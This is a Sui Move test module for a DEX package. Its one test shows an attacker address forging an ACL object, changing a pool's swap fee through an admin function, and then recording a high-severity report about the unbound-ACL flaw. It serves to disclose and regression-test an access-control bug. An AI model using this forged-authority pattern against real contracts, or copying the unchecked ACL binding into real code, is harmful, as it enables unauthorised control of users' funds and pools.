#[test_only]
module mmt_v3::admin_negative_tests;

use mmt_v3::app;
use mmt_v3::admin;
use mmt_v3::create_pool;
use mmt_v3::pool;
use mmt_v3::security_gate;
use mmt_v3::vuln_report as reports;
use mmt_v3::test_helper::{Self as th, USDC};
use mmt_v3::version;
use sui::test_scenario;
use sui::sui::SUI;

/// Demonstrates that an attacker can set swap fee using a forged ACL (bug).
#[test]
public fun attacker_can_set_swap_fee_rate_and_record_report() {
    let owner = @0xA1;
    let attacker = @0xB2;
    let mut scenario = test_scenario::begin(owner);
    let ver = th::take_version(test_scenario::ctx(&mut scenario));

    // Create pool and share
    th::setup(test_scenario::ctx(&mut scenario));
    test_scenario::next_tx(&mut scenario, owner);
    let mut cfg = th::take_config(&mut scenario);
    let mut p = create_pool::new<SUI, USDC>(&mut cfg, 100, &ver, test_scenario::ctx(&mut scenario));
    pool::transfer<SUI, USDC>(p);
    th::return_config(cfg);

    // Attacker forges ACL (pool_admin bound to attacker in this ACL object)
    test_scenario::next_tx(&mut scenario, attacker);
    let acl = app::create_acl_for_testing(test_scenario::ctx(&mut scenario));
    let mut pool_obj = th::take_pool<SUI, USDC>(&mut scenario);
    let old_rate = pool::swap_fee_rate<SUI, USDC>(&pool_obj);
    admin::set_swap_fee_rate<SUI, USDC>(
        &acl,
        &mut pool_obj,
        500,
        &ver,
        test_scenario::ctx(&mut scenario),
    );
    // Assert swap fee was changed by attacker (vulnerability)
    assert!(pool::swap_fee_rate<SUI, USDC>(&pool_obj) == 500);
    th::return_pool<SUI, USDC>(pool_obj);
    app::destroy_acl_for_testing(acl);

    // Initialize SecurityCenter with AdminCap and record this issue
    test_scenario::next_tx(&mut scenario, owner);
    let admin_cap = app::create_for_testing(test_scenario::ctx(&mut scenario));
    reports::init_security_center(&admin_cap, test_scenario::ctx(&mut scenario));
    app::destroy_for_testing(admin_cap);

    test_scenario::next_tx(&mut scenario, attacker);
    let mut center = test_scenario::take_shared<reports::SecurityCenter>(&mut scenario);
    security_gate::record_report(
        &mut center,
        @0x0, // package placeholder in tests
        5,    // high severity
        b"sha256:acl-not-bound-to-pool",
        b"ipfs://report/acl-binding",
        test_scenario::ctx(&mut scenario),
    );
    assert!(reports::len(&center) >= 1);
    test_scenario::return_shared<reports::SecurityCenter>(center);
    version::destroy_version_for_testing(ver);
    test_scenario::end(scenario);
}
